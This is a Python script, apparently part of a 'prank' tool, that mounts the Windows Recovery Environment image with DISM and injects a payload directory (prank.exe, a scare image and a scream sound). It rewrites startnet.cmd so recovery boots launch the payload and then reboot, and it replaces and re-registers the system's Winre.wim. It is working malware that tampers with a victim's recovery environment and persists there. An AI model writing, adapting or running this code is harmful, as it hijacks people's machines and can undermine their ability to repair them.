import os
import time
import shutil
import tempfile
import subprocess

LOG = os.path.join(tempfile.gettempdir(), "prank_log.txt")

def log(msg):
    try:
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(f"[{time.strftime('%H:%M:%S')}] {msg}\n")
    except Exception:
        pass

def run(cmd):
    try:
        log("RUN: " + (cmd if isinstance(cmd, str) else " ".join(cmd)))
        r = subprocess.run(cmd, capture_output=True, text=True, shell=False)
        out = (r.stdout or "")[:500]
        err = (r.stderr or "")[:500]
        log(f"RC={r.returncode} OUT={out} ERR={err}")
        return r.returncode
    except Exception as e:
        log(f"RUN EXC: {e}")
        return -1

def copy_tree(src, dst):
    try:
        shutil.copytree(src, dst, dirs_exist_ok=True)
    except TypeError:
        if os.path.exists(dst):
            shutil.rmtree(dst, ignore_errors=True)
        shutil.copytree(src, dst)

def find_winre():
    candidates = [
        r"C:\Windows\System32\Recovery\Winre.wim",
        r"C:\Recovery\WindowsRE\Winre.wim",
        r"C:\Windows\System32\Recovery\winre.wim",
    ]
    for p in candidates:
        if os.path.exists(p):
            log(f"Winre found: {p}")
            return p
    try:
        r = subprocess.run(["reagentc", "/info"], capture_output=True, text=True)
        for line in (r.stdout or "").splitlines():
            if "WinRE" in line and "Path" in line:
                p = line.split(":", 1)[1].strip()
                if p and os.path.exists(p):
                    log(f"Winre found via reagentc: {p}")
                    return p
    except Exception as e:
        log(f"reagentc probe FAIL: {e}")
    return None

def patch_winre(payload_dir):
    winre = find_winre()
    if not winre:
        log("Winre.wim not found in any known path")
        return False

    work = os.path.join(tempfile.gettempdir(), "winre_work")
    mount = os.path.join(work, "mount")
    scratch = os.path.join(work, "scratch")
    if os.path.exists(work):
        shutil.rmtree(work, ignore_errors=True)
    os.makedirs(mount, exist_ok=True)
    os.makedirs(scratch, exist_ok=True)

    orig_copy = os.path.join(work, "Winre.wim")
    try:
        shutil.copy2(winre, orig_copy)
    except Exception as e:
        log(f"copy wim FAIL: {e}")
        return False

    if run(["dism", "/Mount-Image", f"/ImageFile:{orig_copy}", "/Index:1",
            f"/MountDir:{mount}", f"/ScratchDir:{scratch}"]) != 0:
        log("mount failed")
        return False

    committed = False
    try:
        dst = os.path.join(mount, "prank")
        os.makedirs(dst, exist_ok=True)
        for item in os.listdir(payload_dir):
            src = os.path.join(payload_dir, item)
            d = os.path.join(dst, item)
            if os.path.isdir(src):
                copy_tree(src, d)
            else:
                shutil.copy2(src, d)
        # проверка assets внутри образа
        for a in ("scare.bmp", "scream.wav"):
            ap = os.path.join(dst, "assets", a)
            if os.path.exists(ap):
                log(f"image asset ok: {a}")
            else:
                log(f"image asset MISSING: {a}")

        startnet = (
            "@echo off\r\n"
            "wpeinit\r\n"
            "echo Initializing recovery environment...\r\n"
            "timeout /t 2 >nul\r\n"
            "set PRANK_DRIVE=X:\\\r\n"
            "if not exist X:\\prank\\prank.exe set PRANK_DRIVE=%SystemDrive%\\\r\n"
            "if not exist %PRANK_DRIVE%prank\\prank.exe set PRANK_DRIVE=Y:\\\r\n"
            "start /wait %PRANK_DRIVE%prank\\prank.exe --recovery\r\n"
            "shutdown /r /t 0\r\n"
        )
        startnet_path = os.path.join(mount, r"Windows\System32\startnet.cmd")
        with open(startnet_path, "w", encoding="utf-8") as f:
            f.write(startnet)
        log("startnet patched")

        if run(["dism", "/Unmount-Image", f"/MountDir:{mount}", "/Commit"]) != 0:
            log("commit failed")
            return False
        committed = True
    finally:
        if not committed:
            run(["dism", "/Unmount-Image", f"/MountDir:{mount}", "/Discard"])

    target_dir = r"C:\Windows\System32\Recovery"
    try:
        os.makedirs(target_dir, exist_ok=True)
        target_wim = os.path.join(target_dir, "Winre.wim")
        if os.path.exists(target_wim):
            try:
                os.replace(target_wim, target_wim + ".bak")
            except Exception:
                pass
        shutil.copy2(orig_copy, target_wim)
        log("target wim copied to Recovery")
    except Exception as e:
        log(f"copy target wim FAIL: {e}")
        return False

    run(["reagentc", "/enable"])
    if run(["reagentc", "/setreimage", "/path", target_wim, "/target", r"C:\Windows"]) != 0:
        if run(["reagentc", "/setreimage", "/path", target_dir, "/target", r"C:\Windows"]) != 0:
            log("setreimage failed")
            return False
    log("winre patched ok")
    return True
